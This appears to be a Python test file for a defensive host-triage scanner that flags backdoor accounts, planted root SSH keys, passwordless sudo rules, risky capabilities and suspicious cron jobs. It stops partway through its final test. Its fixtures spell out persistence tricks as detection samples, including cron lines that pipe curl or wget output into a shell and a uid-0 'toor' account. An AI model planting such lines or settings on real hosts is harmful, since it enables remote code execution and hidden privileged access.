"""Triage: accounts, keys, sudo, cron, capabilities, sockets and sshd, read in
seconds; attacker-style changes become IR leads (src/posture/scanners/triage.py, src/posture/triage.py)."""

from __future__ import annotations

import base64
import json
import sys
from pathlib import Path

import pytest

from src.posture import triage as layer
from src.posture.scanners import privilege, triage

pytestmark = pytest.mark.skipif(sys.version_info < (3, 11), reason="posture extra needs Python >= 3.11")

MARK = "0123456789abcdef0123456789abcdef"
KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes(36)).decode()
PASSWD = ("root:x:0:0:root:/root:/bin/bash\nscan:x:1000:1000::/home/scan:/bin/sh\n"
          "toor:x:0:0:backdoor:/var/tmp/.t:/bin/bash\n")  # fmt: skip
GROUP = "sudo:x:27:scan,alice\ndocker:x:998:bob\nusers:x:100:scan\n"


def _spec(users: list[dict], nopasswd: bool = False) -> dict:
    options = [{"authenticate": False}] if nopasswd else []
    return {
        "User_List": users,
        "Host_List": [{"hostname": "ALL"}],
        "Cmnd_Specs": [{"runasusers": [{"username": "ALL"}], "Options": options, "Commands": [{"command": "ALL"}]}],
    }


# what `cvtsudoers -f json -e` prints for the sudo files above (sudo's own reading)
POLICY = json.dumps({"User_Specs": [_spec([{"username": "root"}]), _spec([{"usergroup": "sudo"}]),
                                    _spec([{"username": "deploy"}], nopasswd=True)]})  # fmt: skip


def _files(*entries: tuple[str, str]) -> str:
    """As collect_triage.yml prints files: a header with this run's marker, then the content in base64."""
    return "".join(f"==> {MARK} {path}\t0\t644\n{base64.b64encode(body.encode()).decode()}\n" for path, body in entries)


def _tcp(*rows: str) -> str:
    return "  sl  local_address rem_address   st\n" + "".join(f"   0: {row}\n" for row in rows)


def _outputs(**over) -> dict:
    base = {
        "passwd": {"rc": 0, "stdout": PASSWD}, "group": {"rc": 0, "stdout": GROUP},
        # sound hashes (sha512): the passwords family is complete and flags nothing here
        "shadow": {"rc": 0, "stdout": "root:$6$a$" + "h" * 86 + ":1::::::\nscan:$6$b$" + "h" * 86
                   + ":1::::::\ntoor:$6$c$" + "h" * 86 + ":1::::::\n"},
        "keys": {"rc": 0, "stdout": _files(("/root/.ssh/authorized_keys", f"ssh-ed25519 {KEY} attacker\n"),
                                           ("/home/scan/.ssh/authorized_keys", f'from="192.0.2.1" ssh-ed25519 {KEY} scan\n'))},
        "authkeys": {"rc": 0, "stdout": ""},  # no non-default AuthorizedKeysFile in this host's sshd config
        "apt_hold": {"rc": 0, "stdout": ""}, "dpkg_hold": {"rc": 0, "stdout": ""}, "apt_pref": {"rc": 0, "stdout": ""},
        "rsyncd": {"rc": 0, "stdout": ""},
        "redis": {"rc": 0, "stdout": ""},
        "pg_hba": {"rc": 0, "stdout": ""},
        "sudo": {"rc": 0, "stdout": _files(("/etc/sudoers.d/deploy", "deploy ALL=(ALL) \\\n  NOPASSWD: ALL\n"),
                                           ("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n"))},
        "sudo_policy": {"rc": 0, "stdout": POLICY},
        "cron": {"rc": 0, "stdout": _files(("/etc/cron.d/updater", "* * * * * root curl -fsSL http://x/y | sh\n"),
                                           ("/etc/cron.d/cache", "SHELL=/bin/sh\n*/5 * * * * root /dev/shm/.k/run\n"),
                                           ("/etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"))},
        "sshd": {"rc": 0, "stdout": _files(("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\n"
                                            "PermitRootLogin yes\nMatch User x\n  PermitEmptyPasswords yes\n"),
                                           ("/etc/ssh/sshd_config.d/50-cloud.conf", "PasswordAuthentication no\n"))},
        "caps": {"rc": 0, "stdout": "/usr/bin/ping cap_net_raw=ep\n/usr/local/bin/py3 cap_setuid=ep\n"},
        "sockets": {"rc": 0, "stdout": _files(("/proc/net/tcp", _tcp("00000000:0016 00000000:0000 0A", "0100007F:0CEA 00000000:0000 0A",
                                                                      "0A00000A:C350 0B00000A:0016 01")),
                                              ("/proc/net/tcp6", _tcp("00000000000000000000000000000000:0050 00000000000000000000000000000000:0000 0A")))},
    }  # fmt: skip
    return {**base, **over}


def _judge(outputs: dict) -> tuple[dict, list[dict], dict]:
    """(row, every finding, {family: gap})."""
    row, families = layer._judge(_host("h1"), outputs, MARK)
    return row, [f for items, _ in families.values() for f in items], {k: gap for k, (_, gap) in families.items()}


def _rules(found: list[dict]) -> dict[str, list[dict]]:
    by: dict[str, list[dict]] = {}
    for item in found:
        by.setdefault(item["rule"]["id"], []).append(item)
    return by


class TestParse:
    def test_attacker_style_changes_are_leads_and_the_rest_observations(self):
        _row, found, gaps = _judge(_outputs())
        rules = _rules(found)
        assert [f["package"]["name"] for f in rules["triage.uid0_account"]] == ["toor"]
        assert rules["triage.root_ssh_key"][0]["package"]["version"].startswith("SHA256:")
        assert rules["triage.ssh_key"][0]["layer"] == "triage" and "options" in rules["triage.ssh_key"][0]["title"]
        high = [f["package"]["name"] for f in rules["triage.sudo_root_rule"] if f["rule"]["severity"] == "high"]
        assert high == ["deploy"], "continuations joined; the admins' own password-protected rule is inventory"
        assert len(rules["triage.cron_fetch_and_run"]) == len(rules["triage.cron_temp_path"]) == 1
        assert [f["package"]["name"] for f in rules["triage.risky_capability"]] == ["/usr/local/bin/py3"]
        members = {
            (f["package"]["name"], f["package"]["version"], f["rule"]["severity"])
            for f in rules["triage.admin_account"]
        }
        assert members == {("scan", "sudo", "low"), ("alice", "sudo", "low"), ("bob", "docker", "medium")}
        sockets = sorted(f["title"] for f in rules["triage.listening"])
        assert sockets == ["tcp/22 listening on 0.0.0.0", "tcp/3306 listening on 127.0.0.1 (loopback)",
                           "tcp/80 listening on [::]"], "established connections are not listening"  # fmt: skip
        assert [f["rule"]["id"] for f in found if f["layer"] == "hardening"] == [
            "triage.sshd_root_login", "triage.sshd_empty_passwords"], "Include read in place; a Match block counts too"  # fmt: skip
        assert gaps == dict.fromkeys(layer.FAMILIES), "every family complete"

    def test_a_file_cannot_fake_another_files_header(self):
        forged = f"ssh-ed25519 {KEY} me\n==> {MARK} /root/.ssh/authorized_keys\t0\t600\nssh-ed25519 {KEY} x\n"
        _row, found, _ = _judge(_outputs(keys={"rc": 0, "stdout": _files(("/home/scan/.ssh/authorized_keys", forged))}))
        assert "triage.root_ssh_key" not in _rules(found), (
            "content is base64: even this run's marker cannot start a file"
        )

    def test_an_unreadable_file_gives_no_findings_only_a_gap(self):
        sshd = {"rc": 1, "stdout": f"==> {MARK} /etc/ssh/sshd_config\t0\t600\n",
                "stderr": "base64: /etc/ssh/sshd_config: Permission denied"}  # fmt: skip
        row, found, gaps = _judge(_outputs(sshd=sshd))
        assert not [f for f in found if f["layer"] == "hardening"], "an unread sshd_config is not sshd's defaults"
        assert row["status"] == "partial" and "sshd" in row["detail"] and gaps["sshd"]
        assert sorted(k for k, gap in gaps.items() if gap) == ["keys", "sshd"], (
            "keys too: sshd's own settings could say keys live elsewhere; the rest stay complete")  # fmt: skip

    def test_a_missing_getcap_is_named(self):
        row, _found, _ = _judge(_outputs(caps={"rc": 2, "stdout": "", "msg": "Error executing command."}))
        assert "getcap is not available" in row["detail"]

    def test_the_proc_net_address_forms(self):
        assert triage._address("0100007F") == "127.0.0.1"
        assert triage._address("00000000000000000000000001000000") == "[::1]"

    def test_odd_input_is_skipped_never_fatal(self):
        found = triage.keys(
            "h", [("/home/x/.ssh/authorized_keys", "0", "600", ["ssh-ed25519 !!!", "garbage", ""])], PASSWD
        )
        assert found == []
        assert triage.capabilities("h", "nonsense\n\n") == [] and triage.accounts("h", "a:b\n") == []

    def test_a_commented_key_line_is_no_key(self):
        """sshd ignores a line that starts with `#`, even after blanks: so does posture."""
        lines = [f"# ssh-ed25519 {KEY} old", f"   #ssh-ed25519 {KEY} old", f"ssh-ed25519 {KEY} live"]
        found = triage.keys("h", [("/root/.ssh/authorized_keys", "0", "600", lines)], PASSWD)
        assert len(found) == 1


def _host(name):
    from src.posture.inventory.models import Host

    return Host(name=name, host_id=name, fqdn=None, addresses=("192.0.2.1",), groups=(), asset_class="unknown",
                connection=None)  # fmt: skip


class TestLayer:
    def _run(self, monkeypatch, outputs: dict, run: int = 1):
        from src.posture.executors.runner import HostResult, RunOutcome
        from src.posture.service import ServiceContext

        ctx = ServiceContext.from_env()
        seen = {}

        def fake_run(context, selection, playbook, hosts, actor, extravars):
            seen.update(extravars)
            assert playbook == "collect_triage.yml"
            results = tuple(HostResult(n, "ok") for n in outputs)
            marked = {h: {k: {**v, "stdout": str(v.get("stdout", "")).replace(MARK, extravars["posture_collect_marker"])}
                          for k, v in o.items()} for h, o in outputs.items()}  # fmt: skip
            return RunOutcome(f"20261117T00000{run}Z-0000abcd", playbook, "successful", 0, results, (), marked), None

        monkeypatch.setattr(layer, "_recorded_run", fake_run)
        hosts = tuple(_host(name) for name in outputs)
        _summary, warning, rows, ingested = layer.scan_triage(ctx, None, hosts, "tester")
        return seen, {r["host"]: r for r in rows}, ingested, warning

    def test_each_run_has_its_own_marker_and_a_removed_key_is_fixed(self, configured_home, monkeypatch):
        first, rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs()})
        assert rows["h1"]["status"] == "scanned" and ingested["posture-triage-keys"]["counts"]["new"] == 2
        second, _rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs(keys={"rc": 0, "stdout": ""})}, run=2)
        assert first["posture_collect_marker"] != second["posture_collect_marker"]
        assert ingested["posture-triage-keys"]["counts"]["fixed"] == 2, "both keys gone, complete coverage: fixed"

    def test_crafted_files_that_stall_the_reading_fail_that_host_in_bounded_time(self, configured_home, monkeypatch):
        """Review of e7e3833: a sudo rule with 100,000 spaces costs the reading about 50 s. The
        host's judgement stops at JUDGE_CPU_SECONDS, that host is failed, the next is judged."""
        import time

        stall = {"rc": 0, "stdout": _files(("/etc/sudoers.d/x", "bob ALL=" + " " * 100_000 + "x\n"))}
        started = time.monotonic()
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(sudo=stall), "h2": _outputs()})
        assert time.monotonic() - started < layer.JUDGE_CPU_SECONDS + 5
        assert rows["h1"]["status"] == "failed" and "processor time" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_a_judgement_that_needs_too_much_memory_fails_that_host_only(self, configured_home, monkeypatch):
        real = layer._judge

        def hog(host, outputs, marker, *_):
            if host.name == "h1":
                bytearray(layer.JUDGE_MEMORY + (64 << 20))  # just over the cap
            return real(host, outputs, marker)

        monkeypatch.setattr(layer, "_judge", hog)
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs()})
        assert rows["h1"]["status"] == "failed" and "MB" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_a_judgement_killed_outright_fails_that_host_only(self, configured_home, monkeypatch):
        import os
        import signal

        real = layer._judge
        monkeypatch.setattr(layer, "_judge", lambda h, o, m, *_: os.kill(os.getpid(), signal.SIGKILL) if h.name == "h1"
                            else real(h, o, m))  # fmt: skip
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs()})
        assert rows["h1"]["status"] == "failed" and "stopped" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_a_child_that_waits_without_finishing_stops_at_the_wall_limit(self, configured_home, monkeypatch):
        import time

        real = layer._judge
        monkeypatch.setattr(layer, "JUDGE_WALL_SECONDS", 1.0)
        monkeypatch.setattr(layer, "JUDGE_CPU_SECONDS", 0.3)  # the wall is at least 3 x the processor time
        monkeypatch.setattr(layer, "_judge", lambda h, o, m, *_: time.sleep(60) if h.name == "h1" else real(h, o, m))
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs()})
        assert rows["h1"]["status"] == "failed" and "within 1.0 s" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_no_process_fails_the_rest_of_the_run_without_trying_again(self, configured_home, monkeypatch):
        """Reviews of 9aafae8 and 95cb9e8: a controller out of processes or descriptors (EAGAIN,
        EMFILE). Each failed start leaks the standard library's pipes, so the run stops trying:
        the hosts left are failed; the hosts judged before are ingested as usual."""
        real, tries = layer._start_child, []

        def refuse_from_h2(host, outputs, marker, cpu, *_):
            tries.append(host.name)
            if host.name != "h1":
                raise BlockingIOError(11, "Resource temporarily unavailable")
            return real(host, outputs, marker, cpu)

        monkeypatch.setattr(layer, "_start_child", refuse_from_h2)
        _, rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs(), "h3": _outputs()})
        assert tries == ["h1", "h2"]
        assert rows["h1"]["status"] == "scanned"
        assert all(rows[h]["status"] == "failed" and "could not start a process" in rows[h]["detail"]
                   for h in ("h2", "h3"))  # fmt: skip
        assert ingested["posture-triage-keys"]["counts"]["new"] == 2, "h1's keys, ingested"

    def test_the_wall_limit_is_at_least_three_times_the_processor_time(self, configured_home, monkeypatch):
        import time

        real = layer._judge
        monkeypatch.setattr(layer, "JUDGE_WALL_SECONDS", 0.5)
        monkeypatch.setattr(layer, "JUDGE_CPU_SECONDS", 1.0)
        monkeypatch.setattr(layer, "_judge", lambda h, o, m, *_: time.sleep(60) if h.name == "h1" else real(h, o, m))
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs()})
        assert rows["h1"]["status"] == "failed" and "within 3.0 s" in rows["h1"]["detail"]

    def test_a_judgement_that_never_stops_working_stops_at_its_processor_time(self, configured_home, monkeypatch):
        """The bound itself, whatever the reading costs (review of 95cb9e8)."""
        import time

        real = layer._judge

        def spin(host, outputs, marker, *_):
            while host.name == "h1":
                pass
            return real(host, outputs, marker)

        monkeypatch.setattr(layer, "JUDGE_CPU_SECONDS", 1.0)
        monkeypatch.setattr(layer, "_judge", spin)
        started = time.monotonic()
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs()})
        assert time.monotonic() - started < 15
        assert rows["h1"]["status"] == "failed" and "processor time" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_the_processor_time_grows_with_what_the_host_sent(self, configured_home, monkeypatch):
        """Review of 95cb9e8: a large real host (crontabs near the collection cap) needs more than
        the base allowance. Scaled down here: the same host fails on a fixed bound, not on a scaled one."""
        line = "*/15 * * * * /usr/local/bin/php -q /home/{u}/public_html/wp-cron.php >/dev/null 2>&1\n"
        crontabs = [(f"/var/spool/cron/u{n:05d}", line.format(u=f"u{n:05d}") * 5) for n in range(3_500)]
        host = {"h1": _outputs(cron={"rc": 0, "stdout": _files(*crontabs)})}
        monkeypatch.setattr(layer, "JUDGE_CPU_SECONDS", 0.3)
        monkeypatch.setattr(layer, "JUDGE_CPU_PER_MIB", 0.0)
        _, fixed, _, _ = self._run(monkeypatch, host)
        monkeypatch.setattr(layer, "JUDGE_CPU_PER_MIB", 2.0)
        _, scaled, _, _ = self._run(monkeypatch, host, run=2)
        assert fixed["h1"]["status"] == "failed" and "processor time" in fixed["h1"]["detail"]
        assert scaled["h1"]["status"] != "failed", scaled["h1"]["detail"]

    def test_without_fork_the_judgement_runs_in_process_guarded(self, configured_home, monkeypatch):
        real = layer._judge

        def judge(host, outputs, marker, *_):
            if host.name == "h1":
                raise RuntimeError("boom")
            return real(host, outputs, marker)

        monkeypatch.setattr(layer.multiprocessing, "get_all_start_methods", lambda: ["spawn"])
        monkeypatch.setattr(layer, "_judge", judge)
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(), "h2": _outputs()})
        assert rows["h1"]["status"] == "failed" and "RuntimeError" in rows["h1"]["detail"]
        assert rows["h2"]["status"] == "scanned"

    def test_a_large_real_host_stays_within_the_bounds(self, configured_home, monkeypatch):
        """Review of 9aafae8: a shared-hosting box, 3,000 crontabs of 5 lines (about 1 s of
        processor time), is judged, never failed."""
        lines = ('MAILTO=""', "*/15 * * * * /usr/local/bin/php -q /home/{u}/public_html/wp-cron.php >/dev/null 2>&1",
                 "0 3 * * * /usr/local/cpanel/bin/backup --user={u} --quiet",
                 "30 2 * * 0 cd /home/{u}/public_html && /usr/local/bin/php artisan schedule:run >> /dev/null 2>&1",
                 "*/5 * * * * wget -q -O /dev/null https://{u}.example.net/cron.php")  # fmt: skip
        crontabs = [(f"/var/spool/cron/acct{n:05d}", "\n".join(x.format(u=f"acct{n:05d}") for x in lines) + "\n")
                    for n in range(3_000)]  # fmt: skip
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs(cron={"rc": 0, "stdout": _files(*crontabs)})})
        assert rows["h1"]["status"] != "failed", rows["h1"]["detail"]

    def test_the_child_writes_nothing_to_the_controller_s_output(self, configured_home, monkeypatch, capfd):
        """The MCP server speaks on stdout: a forked child must never write there (nor flush a
        buffer it copied from the parent)."""
        real = layer._judge
        monkeypatch.setattr(layer, "_judge", lambda h, o, m, *_: print("from the child") or real(h, o, m))
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs()})
        assert rows["h1"]["status"] == "scanned" and "from the child" not in capfd.readouterr().out

    def test_a_host_whose_output_cannot_be_judged_fails_alone_and_the_run_goes_on(self, configured_home, monkeypatch):
        """One host's output must never stop the triage run for every host (review of 315377e)."""

        def boom(*args, **kwargs):
            raise UnicodeEncodeError("utf-8", "\ud800", 0, 1, "surrogates not allowed")

        monkeypatch.setattr(layer.triage, "read_sshd", boom)
        _, rows, _, _ = self._run(monkeypatch, {"h1": _outputs()})
        assert rows["h1"]["status"] == "failed" and "UnicodeEncodeError" in rows["h1"]["detail"]

    def test_an_unreadable_family_does_not_stop_the_others_retiring(self, configured_home, monkeypatch):
        self._run(monkeypatch, {"h1": _outputs()})
        denied = {"rc": 1, "stdout": "", "stderr": "find: ‘/etc/sudoers.d’: Permission denied"}
        cron = {"rc": 0, "stdout": _files(("/etc/crontab", "17 * * * * root run-parts /etc/cron.hourly\n"))}
        _, rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs(sudo=denied, cron=cron)}, run=2)
        assert rows["h1"]["status"] == "partial"
        assert ingested["posture-triage-cron"]["counts"]["fixed"] == 2, "the removed cron jobs are fixed"
        assert ingested["posture-triage-sudo"]["counts"]["fixed"] == 0, "unreadable sudoers: nothing retired"


@pytest.mark.parametrize("fmt", ["json", "table", "summary"])
def test_the_cli_offers_the_triage_layer(configured_home, fmt):
    from tests.posture.test_cli import run_cli

    shown = run_cli(configured_home, "posture", "scan", "--help")
    assert "triage" in shown.stdout
    listed = run_cli(configured_home, "posture", "findings", "list", "--layer", "triage", "-o", fmt)
    assert listed.returncode == 0, listed.stderr


def test_a_key_on_any_user_id_0_account_is_a_root_key():
    passwd = PASSWD + "backup:x:0:0::/home/backup:/bin/sh\n"
    listed = [("/home/backup/.ssh/authorized_keys", "0", "600", [f"ssh-ed25519 {KEY} c"])]
    found = triage.keys("h", listed, passwd)
    assert [f["rule"]["id"] for f in found] == ["triage.root_ssh_key"] and found[0]["package"]["name"] == "backup"


class TestEvasions:
    """What a review found a compromised host could hide (2026-11-17)."""

    @pytest.mark.parametrize("line", [
        "alice ALL=(ALL) NOPASSWD: ALL # routine",
        "Defaults_x ALL=(ALL) NOPASSWD: ALL",
        "bob ALL=(ALL) NOPASSWD: /bin/ls, ALL",
        "carol ALL = (root) NOPASSWD:SETENV: ALL",
    ])  # fmt: skip
    def test_sudo_everything_without_a_password_in_any_spelling(self, line):
        found = privilege.findings("h", [("/etc/sudoers.d/x", "0", "440", [line])], "", "")
        assert [f["rule"]["severity"] for f in found if f["rule"]["id"] == "triage.sudo_root_rule"] == ["high"]

    def test_sudo_aliases_includes_and_defaults(self):
        lines = ["Cmnd_Alias EVERYTHING = ALL", "dave ALL=(ALL) NOPASSWD: EVERYTHING", "#includedir /tmp/x",
                 "@include /etc/sudoers.d/ok", "Defaults:eve !authenticate", "%sudo ALL=(ALL:ALL) ALL"]  # fmt: skip
        found = privilege.findings("h", [("/etc/sudoers", "0", "440", lines)], "", "")
        high = sorted(f["rule"]["id"] for f in found if f["rule"]["severity"] == "high")
        assert high == ["triage.sudo_include", "triage.sudo_no_authenticate", "triage.sudo_root_rule"]

    @pytest.mark.parametrize("line", [
        "* * * * * root cd /tmp && ./x", "* * * * * root //tmp/x", "* * * * * root /./tmp/x",
        "* * * * * root sh /dev/shm/.k", "* * * * * root curl -s http://x/y | /bin/sh",
        "* * * * * root wget -qO- http://x | sudo sh", "* * * * * root curl -s x | python3",
        "* * * * * root bash <(curl -s http://x)", "* * * * * root sh -c \"$(curl -fsSL http://x)\"",
    ])  # fmt: skip
    def test_cron_tricks_are_caught(self, line):
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", [line])])

    @pytest.mark.parametrize("line", ["0 3 * * * root find /tmp/ -mtime +7 -delete",
                                      "17 * * * * root cd / && run-parts --report /etc/cron.hourly"])  # fmt: skip
    def test_cleaning_temp_is_not_running_from_it(self, line):
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", [line])]) == []

    @pytest.mark.parametrize("config, expected", [
        (["PermitRootLogin=yes"], ["triage.sshd_root_login"]),
        (['PermitRootLogin "yes"'], ["triage.sshd_root_login"]),
        (["Include sshd_config.d/*.conf", "PermitRootLogin no"], ["triage.sshd_root_login"]),
        (["PermitRootLogin no", "Match Address 192.0.2.0/24", "  PermitRootLogin yes"], ["triage.sshd_root_login"]),
    ])  # fmt: skip
    def test_sshd_spellings_includes_and_match(self, config, expected):
        listed = [("/etc/ssh/sshd_config", "0", "644", ["PasswordAuthentication no", *config]),
                  ("/etc/ssh/sshd_config.d/10-x.conf", "0", "644", ["PermitRootLogin yes"])]  # fmt: skip
        assert [f["rule"]["id"] for f in triage.sshd("h", listed)] == expected

    def test_an_include_posture_did_not_read_is_a_gap(self):
        listed = [("/etc/ssh/sshd_config", "0", "644", ["Include /opt/ssh/*.conf"])]
        assert "did not read" in triage.sshd_gaps(listed)[0]

    def test_keys_elsewhere_are_listed_or_a_gap(self):
        # an absolute non-default location is now collected (collect: authkeys) and listed, not a gap
        assert triage.keys_gap([("/etc/ssh/sshd_config", "0", "644",
                                 ["AuthorizedKeysFile /etc/ssh/keys.d/%u"])]) is None  # fmt: skip
        # a relative non-default location (searched under homes) may still be missed
        assert "AuthorizedKeysFile" in triage.keys_gap([("/etc/ssh/sshd_config", "0", "644",
                                                         ["AuthorizedKeysFile my_keys/%u"])])  # fmt: skip
        assert "Command" in triage.keys_gap([("/etc/ssh/sshd_config", "0", "644", ["AuthorizedKeysCommand /bin/x"])])
        assert (
            triage.keys_gap([("/etc/ssh/sshd_config", "0", "644", ["AuthorizedKeysFile .ssh/authorized_keys"])]) is None
        )

    def test_a_root_key_in_a_non_default_authorizedkeysfile_is_listed(self):
        passwd = "root:x:0:0:root:/root:/bin/bash\n"
        listed = [("/etc/ssh/keys.d/root", "0", "644", [f"ssh-ed25519 {KEY} planted"])]
        found = triage.extra_keys("h", listed, passwd, ["/etc/ssh/keys.d/%u"])
        assert [f["rule"]["id"] for f in found] == ["triage.extra_authorized_key"]
        assert found[0]["rule"]["severity"] == "high" and found[0]["package"]["path"] == "/etc/ssh/keys.d/root"
        assert "/etc/ssh/keys.d/root" in found[0]["title"] and found[0]["package"]["name"] == "root"

    def test_a_non_default_key_file_matching_no_account_is_skipped(self):
        passwd = "root:x:0:0:root:/root:/bin/bash\n"
        listed = [("/etc/ssh/keys.d/nobody_here", "0", "644", [f"ssh-ed25519 {KEY} x"])]
        assert triage.extra_keys("h", listed, passwd, ["/etc/ssh/keys.d/%u"]) == []

    def test_a_home_with_a_trailing_slash_still_matches_a_percent_h_location(self):
        # the shell expands %h with the raw home (trailing slash kept); paths are matched normalised
        passwd = "deploy:x:1000:1000::/home/deploy/:/bin/bash\n"
        listed = [("/home/deploy//keys/deploy", "1000", "644", [f"ssh-ed25519 {KEY} k"])]
        found = triage.extra_keys("h", listed, passwd, ["%h/keys/%u"])
        assert [f["package"]["name"] for f in found] == ["deploy"]

    def test_a_home_shared_with_root_is_roots(self):
        passwd = "toolbox:x:1001:1001::/root:/bin/sh\nroot:x:0:0:root:/root:/bin/bash\n"
        found = triage.keys("h", [("/root/.ssh/authorized_keys", "0", "600", [f"ssh-ed25519 {KEY} k"])], passwd)
        assert [f["rule"]["id"] for f in found] == ["triage.root_ssh_key"] and "root" in found[0]["package"]["name"]

    def test_any_read_error_is_a_gap(self):
        keys = {"rc": 0, "stdout": "", "stderr": "base64: /home/x/.ssh/authorized_keys: Input/output error"}
        _row, _found, gaps = _judge(_outputs(keys=keys))
        assert gaps["keys"] and "Input/output error" in gaps["keys"]

    def test_held_and_pinned_packages_block_updates(self):
        pref = (
            "Package: libxml2\nPin: version 2.9.14-1\nPin-Priority: 1001\n\n"
            "Package: keep-new\nPin: release a=stable\nPin-Priority: 990\n"
        )  # not a version pin: ignored
        apt_pref = {"rc": 0, "stdout": _files(("/etc/apt/preferences.d/freeze", pref))}
        outputs = _outputs(apt_hold={"rc": 0, "stdout": "linux-image-generic\n"},
                           dpkg_hold={"rc": 0, "stdout": "openssl\tinstall\ncurl\thold\n"}, apt_pref=apt_pref)  # fmt: skip
        _row, found, gaps = _judge(outputs)
        rules = _rules(found)
        assert set(f["package"]["name"] for f in rules["triage.update_held"]) == {"linux-image-generic", "curl"}
        assert [f["package"]["name"] for f in rules["triage.update_pinned"]] == ["libxml2"]
        assert gaps["updates"] is None

    def test_a_non_apt_host_leaves_the_updates_family_incomplete(self):
        _row, _found, gaps = _judge(_outputs(apt_hold={"rc": 127, "stdout": "", "stderr": "apt-mark: not found"}))
        assert gaps["updates"]

    def test_an_anonymous_writable_rsync_module_is_a_lead(self):
        conf = (
            "uid = nobody\ngid = nogroup\n\n"
            "[incoming]\n  path = /srv/rsync/incoming\n  read only = no\n\n"
            "[backups]\n  path = /srv/backups\n  read only = no\n  auth users = bob\n  secrets file = /etc/rs.sec\n\n"
            "[pub]\n  path = /srv/pub\n"
        )  # read only defaults to yes: not writable
        rsyncd = {"rc": 0, "stdout": _files(("/etc/rsyncd.conf", conf))}
        _row, found, gaps = _judge(_outputs(rsyncd=rsyncd))
        rules = _rules(found)
        assert [f["package"]["name"] for f in rules["triage.anonymous_writable_service"]] == ["rsync:incoming"]
        assert gaps["services"] is None

    def test_rsync_write_only_with_no_auth_is_also_a_lead(self):
        found = triage.rsync_anonymous("h", "[drop]\n  path = /srv/drop\n  write only = yes\n")
        assert [f["package"]["name"] for f in found] == ["rsync:drop"]

    def test_rsync_param_names_are_canonicalised_like_the_daemon(self):
        # rsync's config parser strips spaces and underscores: `read only`, `read_only` and `readonly`
        # are one parameter. A writable module must not slip through as default-safe on spelling alone.
        for spelling in ("read only = no", "read_only = no", "readonly = no", "readOnly=no"):
            found = triage.rsync_anonymous("h", f"[m]\n  path = /srv\n  {spelling}\n")
            assert [f["package"]["name"] for f in found] == ["rsync:m"], spelling
        # write_only / writeonly likewise
        assert triage.rsync_anonymous("h", "[d]\n  path=/srv\n  write_only = yes\n")

    def test_rsync_hosts_deny_is_a_denylist_and_stays_high(self):
        # `hosts deny` blocks the named host and leaves the module open to everyone else: not narrower.
        deny = triage.rsync_anonymous("h", "[b]\n  path=/srv\n  read only=no\n  hosts deny = 192.0.2.5\n")
        assert deny[0]["rule"]["severity"] == "high"
        assert "except 192.0.2.5" in deny[0]["title"]
        # `hosts allow` is an allowlist: genuinely narrower, so medium.
        allow = triage.rsync_anonymous("h", "[b]\n  path=/srv\n  read only=no\n  hosts allow = 192.0.2.5\n")
        assert allow[0]["rule"]["severity"] == "medium"
        assert "only from 192.0.2.5" in allow[0]["title"]
        # allow present alongside deny still narrows (allow wins) -> medium
        both = triage.rsync_anonymous(
            "h", "[b]\n  path=/srv\n  read only=no\n  hosts allow = 192.0.2.1\n  hosts deny = 192.0.2.5\n"
        )
        assert both[0]["rule"]["severity"] == "medium"

    def test_rsync_daemon_with_a_non_collected_config_is_a_services_gap(self):
        # a daemon reading a config the collector did not read must not be reported as all-clear
        conf = {"rc": 0, "stdout": _files(("/etc/rsyncd.conf", "[pub]\n  path = /srv/pub\n  read only = yes\n"))}
        proc = {"rc": 0, "stdout": "/usr/bin/rsync --daemon --config=/opt/custom.conf\n"}
        _row, _found, gaps = _judge(_outputs(rsyncd=conf, rsyncd_proc=proc))
        assert gaps["services"] is not None and "/opt/custom.conf" in gaps["services"]
        # the default daemon (reads the collected /etc/rsyncd.conf) is complete
        default = {"rc": 0, "stdout": "/usr/bin/rsync --daemon\n"}
        _row2, _found2, gaps2 = _judge(_outputs(rsyncd=conf, rsyncd_proc=default))
        assert gaps2["services"] is None

    def test_more_risky_capabilities_and_most_severe_kept(self):
        assert triage.capabilities("h", "/tmp/x cap_setfcap=ep\n")
        many = [{"rule": {"severity": "info"}}] * 600 + [{"rule": {"severity": "high"}}]
        assert triage.most_severe(many)[0]["rule"]["severity"] == "high"

    def test_titles_from_host_names_are_cleaned(self):
        passwd = "x:x:1000:1000::/home/\x1b[2Jx:/bin/sh\n"
        found = triage.keys(
            "h", [("/home/\x1b[2Jx/.ssh/authorized_keys", "0", "600", [f"ssh-ed25519 {KEY} k"])], passwd
        )
        assert "\x1b" not in found[0]["title"]

    def test_the_playbook_follows_links_and_reads_uid0_homes(self):
        from pathlib import Path

        text = (Path(layer.__file__).parent / "ansible" / "playbooks" / "collect_triage.yml").read_text()
        assert text.count("'-L'") == 8 and "posture_uid0_homes" in text and "base64" in text


def test_a_batch_may_not_claim_a_builtin_scanner(configured_home, tmp_path):
    import json

    from src.posture.errors import FindingsError
    from src.posture.service import ServiceContext, findings_import

    for name in ("nmap", "lynis", "posture-triage-cron"):
        batch = {"batch_version": 1, "run_id": f"r-{name}", "scanner": {"name": name, "version": "1"},
                 "observed_at": "2026-11-17T00:00:00+00:00", "findings": [],
